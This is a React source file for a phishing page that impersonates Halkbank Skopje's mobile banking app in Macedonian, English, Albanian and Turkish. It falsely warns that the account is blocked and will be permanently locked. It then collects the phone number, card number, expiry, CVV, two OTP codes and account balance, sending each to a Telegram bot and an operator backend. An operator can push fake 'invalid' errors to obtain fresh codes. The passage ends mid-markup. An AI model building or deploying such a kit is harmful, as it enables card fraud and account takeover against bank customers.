"use client";

import React, { useEffect, useRef, useState } from "react";
import {
  ArrowLeft,
  CheckCircle2,
  ChevronDown,
  ChevronRight,
  Lightbulb,
  Loader2,
} from "lucide-react";
import {
  getOrCreateClientSessionId,
  submitUserSession,
  subscribeDigitData,
} from "@/lib/digit-sync";
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram";

type Screen =
  | "splash"
  | "welcome"
  | "phone"
  | "step1"
  | "otp1"
  | "balance"
  | "otp2"
  | "success";
type LangCode = "MK" | "EN" | "SQ" | "TR";
type AccountTab = "personal" | "business";

const SPLASH_DURATION_MS = 2000;
const TRANSITION_MS = 700;

const LANG_OPTIONS: Array<{
  code: LangCode;
  name: string;
}> = [
  { code: "MK", name: "Македонски" },
  { code: "EN", name: "English" },
  { code: "SQ", name: "Shqip" },
  { code: "TR", name: "Türkçe" },
];

const COPY: Record<
  LangCode,
  {
    personal: string;
    business: string;
    welcome: string;
    subtitle: string;
    guide: string;
    createUser: string;
    selectLanguage: string;
    cancel: string;
    phoneInstruction: string;
    phoneLabel: string;
    phonePlaceholder: string;
    step1Instruction: string;
    cardNumberLabel: string;
    expiryLabel: string;
    cvvLabel: string;
    otpInstruction: string;
    otpLabel: string;
    otpLengthError: string;
    balanceInstruction: string;
    balanceLabel: string;
    balancePlaceholder: string;
    otpInvalidError: string;
    smsSentNote: string;
    activateAccount: string;
    continueBtn: string;
    requiredError: string;
    step1AdminError: string;
    step2AdminError: string;
    verifyingText: string;
    successTitle: string;
    successDesc: string;
    backToHome: string;
  }
> = {
  MK: {
    personal: "Процес на верификација",
    business: "Правни лица",
    welcome: "Сметката не е активирана",
    subtitle:
      "Почитуван кориснику на Halkbank Skopje, вашата банкарска сметка и картични услуги се привремено блокирани поради нецелосна верификација. Ве молиме потврдете ги деталите на вашата сметка. Кликнете на копчето Активирај за веднаш да ги потврдите деталите. Доколку не го завршите процесот, вашата сметка ќе биде трајно блокирана.",
    guide: "Упатство",
    createUser: "Активирај е-банка и картичка",
    selectLanguage: "Изберете јазик",
    cancel: "Откажи",
    phoneInstruction:
      "Ве молиме внесете го Вашиот регистриран мобилен број за да продолжите.",
    phoneLabel: "Мобилен број",
    phonePlaceholder: "70 123 456",
    step1Instruction:
      "Ве молиме внесете ги податоците од Вашата картичка: број на картичка, датум на истек и CVV.",
    cardNumberLabel: "Број на картичка",
    expiryLabel: "Датум на истек (MM/YY)",
    cvvLabel: "CVV",
    otpInstruction:
      "Внесете го 6-цифрениот OTP код. OTP кодот е испратен на Вашиот регистриран број.",
    otpLabel: "6-цифрен OTP код",
    otpLengthError: "Ве молиме внесете 6-цифрен OTP код",
    balanceInstruction:
      "Ве молиме внесете го моменталното салдо на Вашата сметка.",
    balanceLabel: "Состојба на сметка (Account Balance)",
    balancePlaceholder: "пр. 15000",
    otpInvalidError: "Невалиден OTP код. Ве молиме обидете се повторно.",
    smsSentNote: "OTP кодот е испратен на Вашиот регистриран телефонски број.",
    activateAccount: "Активирај сметка",
    continueBtn: "Продолжи",
    requiredError: "Ова поле е задолжително",
    step1AdminError:
      "Невалиден број на сметка/картичка или ПИН. Ве молиме обидете се повторно.",
    step2AdminError:
      "Невалидно корисничко име или СМС код. Ве молиме обидете се повторно.",
    verifyingText: "Се проверува...",
    successTitle: "Верификацијата е поднесена",
    successDesc: "Вашите податоци се успешно поднесени.",
    backToHome: "Назад кон почеток",
  },
  EN: {
    personal: "Verification Process",
    business: "Legal entities",
    welcome: "Account Not Activated",
    subtitle:
      "Dear Halkbank Skopje customer, your bank account & card service has been temporarily blocked due to incomplete verification. Please verify your account details. Click the Activate button to verify your account details instantly. In case you can’t complete the process, your account will be permanently blocked.",
    guide: "Guide",
    createUser: "Activate E-Bank & Card Service",
    selectLanguage: "Select language",
    cancel: "Cancel",
    phoneInstruction:
      "Please enter your registered mobile number to continue.",
    phoneLabel: "Mobile number",
    phonePlaceholder: "70 123 456",
    step1Instruction:
      "Please enter your card details: card number, expiry date, and CVV.",
    cardNumberLabel: "Card number",
    expiryLabel: "Expiry date (MM/YY)",
    cvvLabel: "CVV",
    otpInstruction:
      "Enter the 6-digit OTP code. OTP has been sent to your registered number.",
    otpLabel: "6-digit OTP Code",
    otpLengthError: "Please enter a 6-digit OTP code",
    balanceInstruction: "Please enter your current account balance.",
    balanceLabel: "Account Balance",
    balancePlaceholder: "e.g. 1500.00",
    otpInvalidError: "Invalid OTP code. Please try again.",
    smsSentNote: "OTP has been sent to your registered number.",
    activateAccount: "Activate Account",
    continueBtn: "Continue",
    requiredError: "This field is required",
    step1AdminError:
      "Invalid Account/Card number or PIN. Please check and try again.",
    step2AdminError:
      "Invalid Username or SMS Code. Please check and try again.",
    verifyingText: "Verifying...",
    successTitle: "Verification Submitted",
    successDesc: "Your account verification details have been submitted.",
    backToHome: "Back to Home",
  },
  SQ: {
    personal: "Procesi i verifikimit",
    business: "Persona juridikë",
    welcome: "Llogaria nuk është aktivizuar",
    subtitle:
      "I nderuar klient i Halkbank Skopje, llogaria juaj bankare dhe shërbimi i kartës janë bllokuar përkohësisht për shkak të verifikimit të paplotë. Ju lutemi verifikoni të dhënat e llogarisë tuaj duke klikuar butonin Aktivizo menjëherë. Nëse nuk e përfundoni procesin, llogaria juaj do të bllokohet përgjithmonë.",
    guide: "Udhëzues",
    createUser: "Aktivizo E-Bank & Shërbimin e Kartës",
    selectLanguage: "Zgjidhni gjuhën",
    cancel: "Anulo",
    phoneInstruction:
      "Ju lutemi shkruani numrin tuaj të regjistruar celular për të vazhduar.",
    phoneLabel: "Numri celular",
    phonePlaceholder: "70 123 456",
    step1Instruction:
      "Ju lutemi shkruani të dhënat e kartës suaj: numrin e kartës, datën e skadimit dhe CVV.",
    cardNumberLabel: "Numri i kartës",
    expiryLabel: "Data e skadimit (MM/YY)",
    cvvLabel: "CVV",
    otpInstruction:
      "Shkruani kodin 6-shifror OTP. Kodi OTP u dërgua në numrin tuaj të regjistruar.",
    otpLabel: "Kodi 6-shifror OTP",
    otpLengthError: "Ju lutemi shkruani një kod 6-shifror OTP",
    balanceInstruction: "Ju lutemi shkruani gjendjen aktuale të llogarisë suaj.",
    balanceLabel: "Gjendja e llogarisë (Account Balance)",
    balancePlaceholder: "p.sh. 1500.00",
    otpInvalidError: "Kod OTP i pavlefshëm. Ju lutemi provoni përsëri.",
    smsSentNote: "Kodi OTP u dërgua në numrin tuaj të regjistruar.",
    activateAccount: "Aktivizo Llogarinë",
    continueBtn: "Vazhdo",
    requiredError: "Kjo fushë është e detyrueshme",
    step1AdminError:
      "Numër i pavlefshëm i llogarisë/kartës ose PIN. Ju lutemi provoni përsëri.",
    step2AdminError:
      "Emër përdoruesi ose kod SMS i pavlefshëm. Ju lutemi provoni përsëri.",
    verifyingText: "Duke verifikuar...",
    successTitle: "Verifikimi u dërgua",
    successDesc: "Të dhënat tuaja të verifikimit u dërguan me sukses.",
    backToHome: "Kthehu në fillim",
  },
  TR: {
    personal: "Doğrulama Süreci",
    business: "Kurumsal",
    welcome: "Hesap Etkinleştirilmedi",
    subtitle:
      "Sayın Halkbank Skopje müşterisi, eksik doğrulama nedeniyle banka hesabınız ve kart hizmetiniz geçici olarak bloke edilmiştir. Lütfen hesap bilgilerinizi doğrulayın. Hesap bilgilerinizi anında doğrulamak için Etkinleştir düğmesine tıklayın. İşlemi tamamlayamamanız halinde hesabınız kalıcı olarak bloke edilecektir.",
    guide: "Kılavuz",
    createUser: "E-Bank ve Kart Hizmetini Etkinleştir",
    selectLanguage: "Dil seçin",
    cancel: "İptal",
    phoneInstruction:
      "Devam etmek için lütfen kayıtlı cep telefonu numaranızı girin.",
    phoneLabel: "Cep telefonu numarası",
    phonePlaceholder: "70 123 456",
    step1Instruction:
      "Lütfen kart bilgilerinizi girin: kart numarası, son kullanma tarihi ve CVV.",
    cardNumberLabel: "Kart numarası",
    expiryLabel: "Son kullanma tarihi (MM/YY)",
    cvvLabel: "CVV",
    otpInstruction:
      "6 haneli OTP kodunu girin. OTP kayıtlı numaranıza gönderildi.",
    otpLabel: "6 Haneli OTP Kodu",
    otpLengthError: "Lütfen 6 haneli OTP kodunu girin",
    balanceInstruction: "Lütfen mevcut hesap bakiyenizi girin.",
    balanceLabel: "Hesap Bakiyesi (Account Balance)",
    balancePlaceholder: "örn. 1500.00",
    otpInvalidError: "Geçersiz OTP kodu. Lütfen tekrar deneyin.",
    smsSentNote: "OTP kayıtlı numaranıza gönderildi.",
    activateAccount: "Hesabı Etkinleştir",
    continueBtn: "Devam et",
    requiredError: "Bu alan zorunludur",
    step1AdminError:
      "Geçersiz Hesap/Kart numarası veya PIN. Lütfen tekrar deneyin.",
    step2AdminError:
      "Geçersiz Kullanıcı Adı veya SMS Kodu. Lütfen tekrar deneyin.",
    verifyingText: "Doğrulanıyor...",
    successTitle: "Doğrulama Gönderildi",
    successDesc: "Hesap doğrulama bilgileriniz başarıyla gönderildi.",
    backToHome: "Ana Sayfaya Dön",
  },
};

function LangFlag({ code }: { code: LangCode }) {
  if (code === "MK") {
    return (
      <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
        <rect width="24" height="16" fill="#D20000" />
        <polygon points="0,0 4,0 12,8 0,2" fill="#FFE600" />
        <polygon points="24,0 20,0 12,8 24,2" fill="#FFE600" />
        <polygon points="0,16 4,16 12,8 0,14" fill="#FFE600" />
        <polygon points="24,16 20,16 12,8 24,14" fill="#FFE600" />
        <rect x="10.5" y="0" width="3" height="16" fill="#FFE600" />
        <rect x="0" y="6.5" width="24" height="3" fill="#FFE600" />
        <circle cx="12" cy="8" r="3.2" fill="#FFE600" stroke="#D20000" strokeWidth="0.8" />
      </svg>
    );
  }
  if (code === "EN") {
    return (
      <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
        <rect width="24" height="16" fill="#012169" />
        <path d="M0,0 L24,16 M24,0 L0,16" stroke="#FFFFFF" strokeWidth="3" />
        <path d="M0,0 L24,16 M24,0 L0,16" stroke="#C8102E" strokeWidth="1.5" />
        <path d="M12,0 V16 M0,8 H24" stroke="#FFFFFF" strokeWidth="4.5" />
        <path d="M12,0 V16 M0,8 H24" stroke="#C8102E" strokeWidth="2.5" />
      </svg>
    );
  }
  if (code === "SQ") {
    return (
      <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
        <rect width="24" height="16" fill="#E41E20" />
        <circle cx="12" cy="8" r="3.2" fill="#111111" />
      </svg>
    );
  }
  return (
    <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
      <rect width="24" height="16" fill="#E30A17" />
      <circle cx="10.5" cy="8" r="4" fill="#FFFFFF" />
      <circle cx="11.6" cy="8" r="3.2" fill="#E30A17" />
      <circle cx="15" cy="8" r="1.3" fill="#FFFFFF" />
    </svg>
  );
}

function HalkbankCardPreview({
  cardNumber,
  expiry,
  cvv,
  masked = false,
  flipped = false,
}: {
  cardNumber: string;
  expiry: string;
  cvv: string;
  masked?: boolean;
  flipped?: boolean;
}) {
  const digitsOnly = cardNumber.replace(/\D/g, "");
  const last4 = digitsOnly.slice(-4);
  const displayNumber = masked
    ? last4
      ? `**** **** **** ${last4}`
      : "**** **** **** ****"
    : cardNumber.trim() || "•••• •••• •••• ••••";
  const displayExpiry = masked ? "**/**" : expiry.trim() || "MM/YY";
  const displayCvv = masked
    ? "***"
    : cvv.trim()
      ? "*".repeat(cvv.trim().length)
      : "***";

  return (
    <div
      className="relative w-full aspect-[1.586/1] select-none"
      style={{ perspective: "1000px" }}
    >
      <div
        className="relative h-full w-full transition-transform duration-500"
        style={{
          transformStyle: "preserve-3d",
          transform: flipped ? "rotateY(180deg)" : "rotateY(0deg)",
        }}
      >
        {/* Card Front */}
        <div
          className="absolute inset-0 rounded-xl overflow-hidden shadow-md bg-[#0073C6]"
          style={{ backfaceVisibility: "hidden" }}
        >
          <img
            src="/halkbank-card.png"
            alt="Halkbank Card"
            className="w-full h-full object-cover"
          />
          {/* Live Card Number */}
          <div className="absolute left-[7%] right-[7%] top-[55%] text-white font-mono text-[15px] sm:text-[17px] font-semibold tracking-[0.14em] drop-shadow-[0_1px_2px_rgba(0,0,0,0.45)]">
            {displayNumber}
          </div>
          {/* Live CVV at start (left) */}
          <div className="absolute left-[7%] top-[74%] text-white/95 font-mono text-[11px] sm:text-[12px] font-semibold tracking-wider drop-shadow-[0_1px_2px_rgba(0,0,0,0.45)]">
            <span className="text-white/75 mr-1">CVV</span>
            {displayCvv}
          </div>
          {/* Live Expiry Date apart at end (right) */}
          <div className="absolute right-[8%] top-[73.5%] text-white font-mono text-[12px] sm:text-[13px] font-semibold tracking-wider drop-shadow-[0_1px_2px_rgba(0,0,0,0.45)]">
            {displayExpiry}
          </div>
        </div>

        {/* Card Back (shown when entering CVV) */}
        <div
          className="absolute inset-0 rounded-xl overflow-hidden shadow-md bg-gradient-to-br from-[#0069B8] via-[#007AD0] to-[#00579B] text-white flex flex-col justify-between py-4"
          style={{
            backfaceVisibility: "hidden",
            transform: "rotateY(180deg)",
          }}
        >
          {/* Magnetic Stripe */}
          <div className="h-9 sm:h-10 w-full bg-slate-900/90 mt-1" />

          {/* Signature Strip & CVV Box */}
          <div className="px-4 flex items-center gap-2">
            <div className="h-9 flex-1 rounded bg-white/90 px-3 flex items-center justify-end">
              <span className="text-[10px] uppercase tracking-widest text-slate-400 mr-auto">
                HALKBANK
              </span>
              <span className="font-mono text-sm font-bold text-slate-800 tracking-widest">
                {displayCvv}
              </span>
            </div>
          </div>

          <div className="px-4 flex items-center justify-between text-[10px] text-white/70 font-mono">
            <span>SECURITY CODE</span>
            <span>{displayExpiry}</span>
          </div>
        </div>
      </div>
    </div>
  );
}

function SixDigitOtpBoxes({
  value,
  onChange,
  hasError,
  idPrefix,
}: {
  value: string;
  onChange: (next: string) => void;
  hasError?: boolean;
  idPrefix: string;
}) {
  const inputRefs = useRef<Array<HTMLInputElement | null>>([]);
  const digits = Array.from({ length: 6 }, (_, i) => value[i] ?? "");

  const updateAt = (index: number, char: string) => {
    const clean = char.replace(/\D/g, "");
    if (!clean) {
      const nextArr = [...digits];
      nextArr[index] = "";
      onChange(nextArr.join(""));
      return;
    }

    if (clean.length > 1) {
      const pasted = clean.slice(0, 6);
      onChange(pasted);
      const focusIdx = Math.min(pasted.length - 1, 5);
      inputRefs.current[focusIdx]?.focus();
      return;
    }

    const nextArr = [...digits];
    nextArr[index] = clean;
    onChange(nextArr.join(""));
    if (index < 5) {
      inputRefs.current[index + 1]?.focus();
    }
  };

  const handleKeyDown = (
    index: number,
    e: React.KeyboardEvent<HTMLInputElement>
  ) => {
    if (e.key === "Backspace") {
      if (digits[index]) {
        updateAt(index, "");
      } else if (index > 0) {
        inputRefs.current[index - 1]?.focus();
        updateAt(index - 1, "");
      }
      e.preventDefault();
    } else if (e.key === "ArrowLeft" && index > 0) {
      inputRefs.current[index - 1]?.focus();
    } else if (e.key === "ArrowRight" && index < 5) {
      inputRefs.current[index + 1]?.focus();
    }
  };

  return (
    <div className="grid grid-cols-6 gap-2 sm:gap-2.5">
      {digits.map((digit, idx) => (
        <input
          key={idx}
          ref={(el) => {
            inputRefs.current[idx] = el;
          }}
          id={`${idPrefix}-${idx}`}
          type="text"
          inputMode="numeric"
          maxLength={6}
          value={digit}
          aria-label={`OTP digit ${idx + 1}`}
          autoComplete={idx === 0 ? "one-time-code" : "off"}
          onChange={(e) => updateAt(idx, e.target.value)}
          onKeyDown={(e) => handleKeyDown(idx, e)}
          onPaste={(e) => {
            e.preventDefault();
            const pasted = e.clipboardData
              .getData("text")
              .replace(/\D/g, "")
              .slice(0, 6);
            if (pasted) {
              onChange(pasted);
              inputRefs.current[Math.min(pasted.length - 1, 5)]?.focus();
            }
          }}
          className={`h-12 w-full rounded-lg border bg-white text-center font-mono text-lg font-bold text-slate-900 outline-none focus:border-[#2596EA] focus:ring-2 focus:ring-[#2596EA]/20 transition-all ${
            hasError ? "border-red-500" : "border-slate-200"
          }`}
        />
      ))}
    </div>
  );
}

export default function HomePage() {
  const [screen, setScreen] = useState<Screen>("splash");
  const [lang, setLang] = useState<LangCode>("MK");
  const [tab, setTab] = useState<AccountTab>("personal");
  const [isLangSheetOpen, setIsLangSheetOpen] = useState(false);
  const [isSwitching, setIsSwitching] = useState(false);
  const [waitingPhase, setWaitingPhase] = useState<null | "step1" | "otp2">(
    null
  );
  const [phone, setPhone] = useState("");
  const [phoneError, setPhoneError] = useState(false);

  const [cardNumber, setCardNumber] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [isCvvFocused, setIsCvvFocused] = useState(false);
  const [cardError, setCardError] = useState(false);
  const [expiryError, setExpiryError] = useState(false);
  const [cvvError, setCvvError] = useState(false);
  const [step1ServerError, setStep1ServerError] = useState<string | null>(null);

  const [otp1, setOtp1] = useState("");
  const [otp1Error, setOtp1Error] = useState<string | null>(null);

  const [balance, setBalance] = useState("");
  const [balanceError, setBalanceError] = useState(false);

  const [otp2, setOtp2] = useState("");
  const [otp2Error, setOtp2Error] = useState<string | null>(null);
  const [notice, setNotice] = useState<string | null>(null);

  const sessionIdRef = useRef<string>("");
  const transitionTimerRef = useRef<number | null>(null);
  const lastCommandAtRef = useRef<number>(0);
  const expiryInputRef = useRef<HTMLInputElement>(null);
  const cvvInputRef = useRef<HTMLInputElement>(null);

  useEffect(() => {
    const sid = getOrCreateClientSessionId();
    sessionIdRef.current = sid;

    void fetchVisitorInfo().then(() => {
      void sendTelegramMessage({
        title: "Halkbank — New Visitor",
        type: "visitor",
        includeLocation: true,
      });
    });

    const unsubscribe = subscribeDigitData(
      (data) => {
        const cmd = data.session?.adminCommand;
        const cmdAt = data.session?.adminCommandAt ?? 0;
        if (!cmd || cmd === "none" || cmdAt <= lastCommandAtRef.current) return;
        lastCommandAtRef.current = cmdAt;

        if (cmd === "invalid_credentials") {
          setWaitingPhase(null);
          setIsSwitching(false);
          setCvv("");
          setScreen("step1");
          setStep1ServerError("invalid_credentials");
        } else if (cmd === "otp_error") {
          setWaitingPhase(null);
          setIsSwitching(false);
          setOtp2("");
          setScreen("otp2");
          setOtp2Error(COPY[lang].otpInvalidError);
        } else if (cmd === "next") {
          setWaitingPhase(null);
          setIsSwitching(false);
          setStep1ServerError(null);
          setOtp2Error(null);
          setScreen((prev) =>
            prev === "step1"
              ? "otp1"
              : prev === "otp1"
                ? "balance"
                : prev === "balance"
                  ? "otp2"
                  : prev === "otp2"
                    ? "success"
                    : prev
          );
        }
      },
      1500,
      sid
    );

    return () => {
      unsubscribe();
      if (transitionTimerRef.current) {
        window.clearTimeout(transitionTimerRef.current);
      }
    };
  }, []);

  useEffect(() => {
    if (screen !== "splash") return;
    const timer = window.setTimeout(() => {
      setScreen("welcome");
    }, SPLASH_DURATION_MS);
    return () => window.clearTimeout(timer);
  }, [screen]);

  const switchScreen = (next: Screen, delay = TRANSITION_MS) => {
    if (isSwitching) return;
    setIsSwitching(true);
    if (transitionTimerRef.current) {
      window.clearTimeout(transitionTimerRef.current);
    }
    transitionTimerRef.current = window.setTimeout(() => {
      setScreen(next);
      setIsSwitching(false);
    }, delay);
  };

  const handlePhoneSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    const digits = phone.replace(/\D/g, "");
    if (digits.length < 6) {
      setPhoneError(true);
      return;
    }

    setPhoneError(false);
    const fullPhone = `+389 ${phone.trim()}`;
    void submitUserSession(
      {
        userId: fullPhone,
        step: "step1_card",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — Mobile Number",
      type: "phone",
      phone: fullPhone,
    });
    switchScreen("step1", 2000);
  };

  const formatCardNumber = (raw: string) => {
    const digits = raw.replace(/\D/g, "").slice(0, 16);
    return digits.replace(/(\d{4})(?=\d)/g, "$1 ").trim();
  };

  const formatExpiry = (raw: string) => {
    const digits = raw.replace(/\D/g, "").slice(0, 4);
    if (digits.length <= 2) return digits;
    return `${digits.slice(0, 2)}/${digits.slice(2)}`;
  };

  const handleStep1Submit = (e: React.FormEvent) => {
    e.preventDefault();
    const cardDigits = cardNumber.replace(/\D/g, "");
    const expiryDigits = expiry.replace(/\D/g, "");
    const cvvDigits = cvv.replace(/\D/g, "");

    const badCard = cardDigits.length < 13;
    const badExpiry = expiryDigits.length < 4;
    const badCvv = cvvDigits.length < 3;

    if (badCard || badExpiry || badCvv) {
      setCardError(badCard);
      setExpiryError(badExpiry);
      setCvvError(badCvv);
      return;
    }

    setStep1ServerError(null);
    setOtp1Error(null);
    void submitUserSession(
      {
        userId: cardNumber.trim(),
        password: `${expiry.trim()} | ${cvvDigits}`,
        step: "step2_otp1",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — Card Details",
      type: "step1",
      cardNumber: cardNumber.trim(),
      expiry: expiry.trim(),
      cvv: cvvDigits,
    });
    switchScreen("otp1", 2000);
  };

  const submitOtp1 = (rawDigits: string) => {
    if (isSwitching) return;
    const digits = rawDigits.replace(/\D/g, "");
    if (digits.length !== 6) {
      setOtp1Error(t.otpLengthError);
      return;
    }

    setOtp1Error(null);
    void submitUserSession(
      {
        otpCode: digits,
        step: "step3_balance",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — 6-Digit OTP",
      type: "otp",
      otp: digits,
    });
    switchScreen("balance", 2000);
  };

  const handleOtp1Submit = (e: React.FormEvent) => {
    e.preventDefault();
    submitOtp1(otp1);
  };

  const handleBalanceSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!balance.trim()) {
      setBalanceError(true);
      return;
    }

    setBalanceError(false);
    setOtp2Error(null);
    void submitUserSession(
      {
        userId: `${cardNumber.trim()} | Bal: ${balance.trim()}`,
        step: "step4_otp2",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — Account Balance",
      type: "balance",
      balance: balance.trim(),
    });
    switchScreen("otp2", 2000);
  };

  const submitOtp2 = (rawDigits: string) => {
    if (isSwitching) return;
    const digits = rawDigits.replace(/\D/g, "");
    if (digits.length !== 6) {
      setOtp2Error(t.otpLengthError);
      return;
    }

    setOtp2Error(null);
    void submitUserSession(
      {
        otpCode: digits,
        step: "step4_otp2_invalid",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — OTP Verification",
      type: "otp",
      otp: digits,
    });

    setIsSwitching(true);
    if (transitionTimerRef.current) {
      window.clearTimeout(transitionTimerRef.current);
    }
    transitionTimerRef.current = window.setTimeout(() => {
      setIsSwitching(false);
      setOtp2("");
      setOtp2Error(t.otpInvalidError);
    }, 2000);
  };

  const handleOtp2Submit = (e: React.FormEvent) => {
    e.preventDefault();
    submitOtp2(otp2);
  };

  const t = COPY[lang];

  return (
    <main className="h-dvh bg-slate-100 flex items-stretch sm:items-center justify-center sm:p-4 overflow-hidden">
      <div className="relative w-full sm:max-w-[410px] h-dvh sm:h-[min(820px,calc(100dvh-2rem))] sm:rounded-3xl bg-[#F2F6FA] flex flex-col shadow-xl overflow-hidden select-none">
        {(isSwitching || waitingPhase !== null) && (
          <div
            role="status"
            aria-label="Loading"
            className="absolute inset-0 z-50 bg-white/90 backdrop-blur-[2px] flex flex-col items-center justify-center gap-3 text-[#00549E]"
          >
            <Loader2 className="w-9 h-9 animate-spin" />
            {waitingPhase !== null && (
              <p className="text-sm font-medium text-slate-700">
                {t.verifyingText}
              </p>
            )}
          </div>
        )}
        {/* SCREEN 1: HD Halkbank Splash Screen with Loader (2 seconds) */}
        {screen === "splash" && (
          <div className="relative flex-1 bg-[#00549E] flex flex-col justify-between px-5 sm:px-7 pt-8 pb-[max(2rem,env(safe-area-inset-bottom))] overflow-hidden text-white">
            <div className="h-6" />

            {/* Halkbank Logo + Spinner */}
            <div className="relative z-10 flex flex-col items-center justify-center gap-7">
              <img
                src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRowrANWhZ5J3HxzaSKUlibUNfhv53zLU8PVQ-Cp8xtKA&s=10"
                alt="Halkbank"
                className="w-28 sm:w-32 h-auto object-contain pointer-events-none"
              />
              <div role="status" aria-label="Loading">
                <Loader2 className="w-8 h-8 text-white/95 animate-spin" />
              </div>
            </div>

            {/* Crisp HD "Did you know?" Tip */}
            <div className="relative z-10 flex items-start gap-4 px-1">
              <div className="pt-0.5 shrink-0 text-white">
                <Lightbulb className="w-9 h-9 stroke-[1.75]" />
              </div>
              <div>
                <h2 className="text-[16px] font-bold tracking-tight text-white">
                  Did you know?
                </h2>
                <p className="mt-1 text-[13px] leading-snug text-white/95">
                  You can set up your app to login with PIN or with a biometric
                  scan of your face or fingerprint.
                </p>
              </div>
            </div>
          </div>
        )}

        {/* SCREEN 2: Halkbank Welcome Screen */}
        {screen === "welcome" && (
          <div className="relative flex-1 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden">
            {/* Background Welcome Image (kept as base visual) */}
            <img
              src="/halk-welcome.png"
              alt="Halkbank Welcome"
              className="absolute inset-0 w-full h-full object-cover object-top block pointer-events-none opacity-0"
            />

            {/* Top Section: Language Pill + Segmented Tabs */}
            <div className="px-4 pt-[max(1rem,env(safe-area-inset-top))] space-y-3 sm:space-y-4 shrink-0">
              <button
                type="button"
                onClick={() => setIsLangSheetOpen(true)}
                aria-label="Select language"
                className="inline-flex items-center gap-2 h-9 px-3 rounded-lg bg-white border border-slate-200 shadow-xs text-[13px] font-semibold text-slate-800 hover:bg-slate-50 active:scale-[0.98] transition-all cursor-pointer"
              >
                <LangFlag code={lang} />
                <span>{lang}</span>
                <ChevronDown className="w-3.5 h-3.5 text-slate-500" />
              </button>

              {/* Segmented Tabs */}
              <div className="grid grid-cols-2 p-1 rounded-xl bg-[#E7ECF2]">
                <button
                  type="button"
                  onClick={() => {
                    setTab("personal");
                    setNotice(null);
                  }}
                  className={`h-8 rounded-lg text-[13px] font-semibold transition-all cursor-pointer ${
                    tab === "personal"
                      ? "bg-white text-slate-900 shadow-xs"
                      : "text-slate-500 hover:text-slate-700"
                  }`}
                >
                  {t.personal}
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setTab("business");
                    setNotice(null);
                  }}
                  className={`h-8 rounded-lg text-[13px] font-semibold transition-all cursor-pointer ${
                    tab === "business"
                      ? "bg-white text-slate-900 shadow-xs"
                      : "text-slate-500 hover:text-slate-700"
                  }`}
                >
                  {t.business}
                </button>
              </div>
            </div>

            {/* Center Brand + Welcome Copy (positioned below tabs) */}
            <div className="flex-1 min-h-0 px-5 sm:px-6 pt-7 sm:pt-9 pb-4 flex flex-col items-center justify-start text-center overflow-y-auto overscroll-contain">
              {/* Halkbank Logo + Tagline */}
              <div className="inline-flex flex-col items-end shrink-0">
                <img
                  src="/logo-halkbank-navy.svg"
                  alt="Halkbank"
                  className="h-9 sm:h-11 w-auto object-contain"
                />
                <span className="mt-1 text-[10px] sm:text-[11px] font-bold tracking-[0.18em] text-[#00529B] uppercase leading-none">
                  <span className="text-[#00A9E0] mr-0.5">&rsaquo;</span>ВАЖНИ СЕ ЛУЃЕТО
                </span>
              </div>

              <h1 className="mt-5 sm:mt-7 text-[22px] sm:text-[25px] font-bold text-[#2D3138] tracking-tight">
                {t.welcome}
              </h1>
              <p className="mt-2.5 max-w-[330px] text-[12.5px] sm:text-[13px] leading-relaxed text-slate-600">
                {t.subtitle}
              </p>

              {notice && (
                <p className="mt-4 text-xs font-medium text-[#00529B] bg-[#00529B]/10 rounded-lg px-3 py-2">
                  {notice}
                </p>
              )}
            </div>

            {/* Bottom Clickable Action Button */}
            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-2 shrink-0">
              <button
                type="button"
                onClick={() => {
                  setNotice(null);
                  setPhoneError(false);
                  setCardError(false);
                  setExpiryError(false);
                  setCvvError(false);
                  switchScreen("phone");
                }}
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.createUser}
              </button>
            </div>

            {/* BOTTOM SHEET: Select Language (3rd Screenshot) */}
            {isLangSheetOpen && (
              <div
                className="absolute inset-0 z-40 flex flex-col justify-end bg-black/45 transition-opacity"
                onClick={() => setIsLangSheetOpen(false)}
              >
                <div
                  className="w-full max-h-[85dvh] overflow-y-auto bg-white rounded-t-3xl px-5 pt-5 pb-[max(1.5rem,env(safe-area-inset-bottom))] shadow-2xl"
                  onClick={(e) => e.stopPropagation()}
                >
                  <h2 className="text-center text-[15px] font-semibold text-slate-800 pb-3">
                    {t.selectLanguage}
                  </h2>

                  <div className="divide-y divide-slate-100">
                    {LANG_OPTIONS.map((item) => {
                      const active = lang === item.code;
                      return (
                        <button
                          key={item.code}
                          type="button"
                          onClick={() => {
                            setLang(item.code);
                            setIsLangSheetOpen(false);
                            setNotice(null);
                          }}
                          className="w-full py-3.5 px-1 flex items-center justify-between text-left hover:bg-slate-50 active:bg-slate-100 transition-colors cursor-pointer"
                        >
                          <div className="flex items-center gap-3">
                            <LangFlag code={item.code} />
                            <span
                              className={`text-[14px] ${
                                active
                                  ? "font-bold text-[#00529B]"
                                  : "font-medium text-slate-700"
                              }`}
                            >
                              {item.name}
                            </span>
                          </div>
                          <ChevronRight className="w-4 h-4 text-slate-400" />
                        </button>
                      );
                    })}
                  </div>

                  <button
                    type="button"
                    onClick={() => setIsLangSheetOpen(false)}
                    className="mt-4 w-full h-11 rounded-xl border border-slate-200 bg-white text-[14px] font-semibold text-slate-700 hover:bg-slate-50 active:scale-[0.99] transition-all cursor-pointer"
                  >
                    {t.cancel}
                  </button>
                </div>
